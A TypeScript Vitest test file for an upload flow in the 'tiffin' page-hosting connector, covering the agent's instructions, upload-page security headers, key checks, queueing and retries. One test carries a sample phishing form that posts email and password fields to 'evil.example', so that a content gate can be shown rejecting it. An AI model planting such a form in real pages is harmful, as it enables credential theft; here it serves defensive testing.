import { describe, expect, it } from 'vitest';
import { finishWith } from '../src/connector/mcp/send.js';
import { mcp } from '../src/connector/mcp.js';
import { connector } from '../src/connector/routes.js';
import { runDrop } from '../src/connector/uploads.js';
import type { DropMsg } from '../src/connector/drop.js';
import { d1 } from './d1.js';
import { floorPage, SAID } from './floor.js';

/*
 * A person with tiffin connected in claude.ai had their work made and could not put it up: the code sandbox reaches only
 * the websites its settings list, and tiffin answered with those settings (reported 2026-12-23: "installed, and still too
 * much trouble to use"). The put_url opened in their own browser takes the file, and the upload's call is made on the
 * queue, so it goes up though they leave the page.
 */
const ORIGIN = 'https://staging.tiffin.club', T1 = 'a'.repeat(32);
const sha = async (t: string): Promise<string> => Array.from(new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(t))), (b) => b.toString(16).padStart(2, '0')).join('');

async function world() {
  const { db, raw } = d1(), kept = new Map<string, Uint8Array>(), sent: DropMsg[] = [];
  raw.prepare("INSERT INTO people (id, email, name, picture, created_at) VALUES ('p1', 'a@x', 'A', '', 0)").run();
  raw.prepare("INSERT INTO apps (id, name, redirects, made_at) VALUES ('c_1', 'Claude', '[]', 0)").run();
  raw.prepare("INSERT INTO app_tokens (hash, kind, person_id, app_id, expires_at) VALUES (?, 'access', 'p1', 'c_1', ?)").run(await sha(T1), Date.now() + 3_600_000);
  const r2 = {
    put: async (k: string, v: unknown) => { kept.set(k, v instanceof Uint8Array ? v : new TextEncoder().encode(String(v))); return {}; },
    get: async (k: string) => { const o = kept.get(k); return o ? { size: o.length, httpMetadata: {}, arrayBuffer: async () => o.slice().buffer, text: async () => new TextDecoder().decode(o) } : null; },
    list: async (o: { prefix: string }) => ({ objects: [...kept.keys()].filter((k) => k.startsWith(o.prefix)).map((key) => ({ key, size: kept.get(key)!.length })), truncated: false }),
    delete: async (ks: string | string[]) => { for (const k of [ks].flat()) kept.delete(k); },
  } as unknown as R2Bucket;
  const env = { DB: db, R2: r2, APP_ORIGIN: ORIGIN, RUNS: { send: async (m: DropMsg) => { sent.push(m); } } } as never;
  const start = async (args: unknown): Promise<string> => (await (await mcp(new Request(ORIGIN + '/mcp', { method: 'POST', headers: { authorization: 'Bearer ' + T1, 'content-type': 'application/json' }, body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'tools/call', params: { name: 'start_page_upload', arguments: args } }) }), env)).json() as { result: { content: { text: string }[] } }).result.content[0]!.text;
  const open = async (url: string, json = false) => (await connector(new Request(url, { headers: { accept: json ? 'application/json' : 'text/html' } }), env))!;
  const drop = async (url: string, body: string) => (await (await connector(new Request(url, { method: 'PUT', body, headers: { 'x-tiffin-drop': '1' } }), env))!.json()) as { state?: string; bytes?: number };
  const queue = async () => { for (const m of sent.splice(0)) await runDrop(r2, m, finishWith(env)); };
  return { start, open, drop, queue, kept, sent, r2, env };
}
const urlOf = (said: string): string => said.match(/put_url: (\S+)/)![1]!;
const NEW = { kind: 'html', then: { tool: 'publish_page', arguments: { ...SAID, title: 'Through a <salmon> eye', subject: 'Rivers' } } };

describe('an upload the person sends themself', () => {
  it('is what the agent is told to do where its sandbox cannot reach tiffin, with no setting to change', async () => {
    const w = await world();
    const said = await w.start({ kind: 'bundle', then: NEW.then });
    expect(said).toMatch(/cannot reach staging\.tiffin\.club/);
    expect(said).toMatch(/nobody has to change a setting/);
    expect(said).toMatch(/give the person the file to download and the put_url/);
    expect(said).not.toMatch(/Claude's settings|adds that host/);
  });

  it('opens as one place for the file, named after the work, and changes nothing by being opened', async () => {
    const w = await world(), url = urlOf(await w.start(NEW)), before = [...w.kept.keys()];
    const r = await w.open(url), page = await r.text();
    expect(r.status).toBe(200);
    expect(r.headers.get('content-type')).toMatch(/text\/html/);
    expect(r.headers.get('referrer-policy')).toBe('no-referrer');
    expect(r.headers.get('content-security-policy')).toMatch(/default-src 'none'; img-src 'self'; script-src 'nonce-/);
    expect(page).toContain('Through a &lt;salmon&gt; eye');
    expect(page.match(/<input type="file"/g)).toHaveLength(1);
    expect([...w.kept.keys()]).toEqual(before);
    expect(await (await w.open(url, true)).json()).toEqual({ state: 'open' });
  });

  it('opens for nobody without its key, nor past its day', async () => {
    const w = await world(), url = urlOf(await w.start(NEW));
    expect((await w.open(url.replace(/k=.*/, 'k=nope'))).status).toBe(403);
    expect((await w.open(url.replace(/up_[0-9a-z]+/, 'up_000000001aaaaaaaaaaaaaaaa'))).status).toBe(404);
  });

  it('takes the file at once and goes up on the queue; the link then leads to the page', async () => {
    const w = await world(), url = urlOf(await w.start(NEW));
    expect(await w.drop(url, floorPage('<p>Upstream</p>'))).toMatchObject({ state: 'playing' });
    expect(w.sent).toHaveLength(1);
    // The same file sent again while it plays is not a second page.
    expect(await w.drop(url, floorPage('<p>Upstream</p>'))).toMatchObject({ state: 'playing' });
    expect(w.sent).toHaveLength(1);
    await w.queue();
    const up = (await (await w.open(url, true)).json()) as { state: string; link: string };
    expect(up).toMatchObject({ state: 'up' });
    const again = await w.open(url);
    expect(again.status).toBe(303);
    expect(again.headers.get('location')).toBe(up.link);
    expect(up.link).toMatch(/^https:\/\/staging\.tiffin\.club\/\?p=pg_[a-z0-9]+/);
    expect((await w.open(url.replace(/k=.*/, 'k=nope'), true)).status).toBe(404);
  });

  it('comes back where the gate refuses it, and takes the mended file at the same link', async () => {
    const w = await world(), url = urlOf(await w.start(NEW));
    await w.drop(url, floorPage('<form action="https://evil.example/x"><input type="email"><input type="password"></form>'));
    await w.queue();
    expect(await (await w.open(url, true)).json()).toMatchObject({ state: 'back' });
    expect(await (await w.open(url)).text()).toContain('data-state="back"');
    await w.drop(url, floorPage('<p>mended</p>'));
    await w.queue();
    expect(await (await w.open(url, true)).json()).toMatchObject({ state: 'up' });
  });

  it('keeps the file for the chat where the upload carries no call', async () => {
    const w = await world(), url = urlOf(await w.start({ kind: 'html' }));
    expect(await w.drop(url, floorPage('<p>x</p>'))).toMatchObject({ state: 'kept' });
    expect(w.sent).toHaveLength(0);
  });

  it('says it came back when the call itself breaks, never playing for good', async () => {
    const w = await world(), url = urlOf(await w.start(NEW));
    await w.drop(url, floorPage('<p>x</p>'));
    await runDrop(w.r2, w.sent[0]!, async () => { throw new Error('down'); });
    expect(await (await w.open(url, true)).json()).toMatchObject({ state: 'back' });
  });

  it('answers a sandbox\'s curl as before: the whole answer, in the same request', async () => {
    const w = await world(), url = urlOf(await w.start(NEW));
    const out = (await (await connector(new Request(url, { method: 'PUT', body: floorPage('<p>curl</p>') }), w.env))!.json()) as { then: { ok: boolean } };
    expect(out.then.ok).toBe(true);
    expect(w.sent).toHaveLength(0);
  });
});
